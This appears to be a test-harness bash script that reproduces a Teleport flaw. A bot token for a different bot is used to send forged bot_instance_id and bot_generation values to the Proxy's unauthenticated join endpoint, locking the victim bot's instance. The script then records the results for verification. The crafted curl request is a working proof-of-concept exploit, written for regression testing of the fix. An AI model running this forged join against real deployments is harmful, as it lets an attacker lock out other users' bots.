#!/usr/bin/env bash
# Forged bot parameters on the unauthenticated Proxy join endpoint.
#
# Before the fix, `/webapi/host/credentials` forwarded the client's JSON body to Auth as
# the Proxy, and Auth trusted `bot_instance_id` / `bot_generation` from it. A token-method
# join is renewable, so a forged instance whose generation cannot be verified is treated
# as a stolen certificate and LOCKED, and the lock targets only the instance ID.
#
# The actor uses a valid token for a DIFFERENT bot (`forge-attacker`) and names the
# victim's instance ID with a wrong generation. It then renews the victim. It records
# what happens at each step and doesn't judge the result. The module's checks do that.
#
# Deliberately no `set -e`: a step that goes wrong must still be RECORDED, because a
# missing record is indistinguishable from a crashed actor.
set -uo pipefail

OBS=/out/observations.json
FORGED_GENERATION=99
mkdir -p /out
echo '[]' > "$OBS"

record() { # record <case> <after-json>
  jq --arg case "$1" --arg at "$(date -u +%Y-%m-%dT%H:%M:%SZ)" \
     --arg actor scripts/forge-bot-params.sh --argjson after "$2" \
     '. + [{case: $case, at: $at, actor: $actor, after: $after}]' "$OBS" > "$OBS.tmp" &&
    mv "$OBS.tmp" "$OBS"
  echo "[forge] recorded $1: $2"
}

# Teleport encodes bot identity fields in the certificate subject (lib/tlsca/ca.go):
# instance ID 1.3.9999.2.20, generation 1.3.9999.1.14. Compare OIDs exactly.
cert_field() { # cert_field <pem-file> <oid>
  openssl x509 -in "$1" -noout -subject -nameopt sep_multiline 2>/dev/null |
    awk -v oid="$2" '{ sub(/^[ \t]+/, ""); i = index($0, "="); if (substr($0, 1, i - 1) == oid) print substr($0, i + 1) }'
}

{
  cat /etc/legacy-bot.yaml
  printf '\nonboarding:\n  join_method: token\n  token: forge-victim-token\n'
} > /tmp/victim.yaml

victim_stage() { # victim_stage <case> -> records joined/generation/instance
  local log="/tmp/$1.log" joined=no
  timeout 45s tbot start --oneshot -c /tmp/victim.yaml > "$log" 2>&1 && joined=yes
  cat "$log"
  record "$1" "$(jq -n --arg joined "$joined" \
    --arg instance "$(cert_field /var/lib/tbot/tlscert 1.3.9999.2.20)" \
    --arg generation "$(cert_field /var/lib/tbot/tlscert 1.3.9999.1.14)" \
    --arg locked "$(grep -qiE 'locked' "$log" && echo yes || echo no)" \
    '{joined: $joined, instance: $instance, generation: $generation, lock_reported: $locked}')"
}

echo "=== victim onboarding ==="
victim_stage victim-initial
victim_instance="$(cert_field /var/lib/tbot/tlscert 1.3.9999.2.20)"

echo "=== forged join for forge-attacker naming victim instance $victim_instance ==="
openssl genpkey -algorithm EC -pkeyopt ec_paramgen_curve:P-256 -out /tmp/forge.key 2>/dev/null
openssl pkey -in /tmp/forge.key -pubout -out /tmp/forge.pub
body="$(jq -n --arg pub "$(base64 -w0 /tmp/forge.pub)" --arg instance "$victim_instance" \
  --argjson generation "$FORGED_GENERATION" \
  '{token: "forge-attacker-token", role: "Bot", hostID: "", public_tls_key: $pub,
    bot_instance_id: $instance, bot_generation: $generation}')"
status="$(curl -sS -o /tmp/forge-resp.json -w '%{http_code}' --max-time 30 \
  -H 'Content-Type: application/json' --data "$body" \
  "https://$PROXY_ADDR/webapi/host/credentials")"
cat /tmp/forge-resp.json; echo
issued_instance= issued_generation=
if jq -er '.tls' /tmp/forge-resp.json > /dev/null 2>&1; then
  jq -r '.tls | @base64d' /tmp/forge-resp.json > /tmp/forge-cert.pem
  issued_instance="$(cert_field /tmp/forge-cert.pem 1.3.9999.2.20)"
  issued_generation="$(cert_field /tmp/forge-cert.pem 1.3.9999.1.14)"
fi
record forged-join "$(jq -n --arg status "$status" \
  --arg victim "$victim_instance" --arg issued "$issued_instance" \
  --arg generation "$issued_generation" --arg forged "$FORGED_GENERATION" \
  --arg error "$(jq -r '.error.message // .message // empty' /tmp/forge-resp.json 2>/dev/null | head -c 400)" \
  '{http_status: $status, forged_instance: $victim, forged_generation: $forged,
    issued_instance: $issued, issued_generation: $generation, error: $error,
    adopted_victim_instance: (if $issued == "" then "no-cert"
                              elif $issued == $victim then "yes" else "no" end)}')"

# A lock reaches Auth's lock watcher asynchronously. Give a pre-fix lock time to land so
# the renewal below observes it rather than racing it.
sleep 5

echo "=== victim renewal ==="
victim_stage victim-renewal

exec sleep infinity
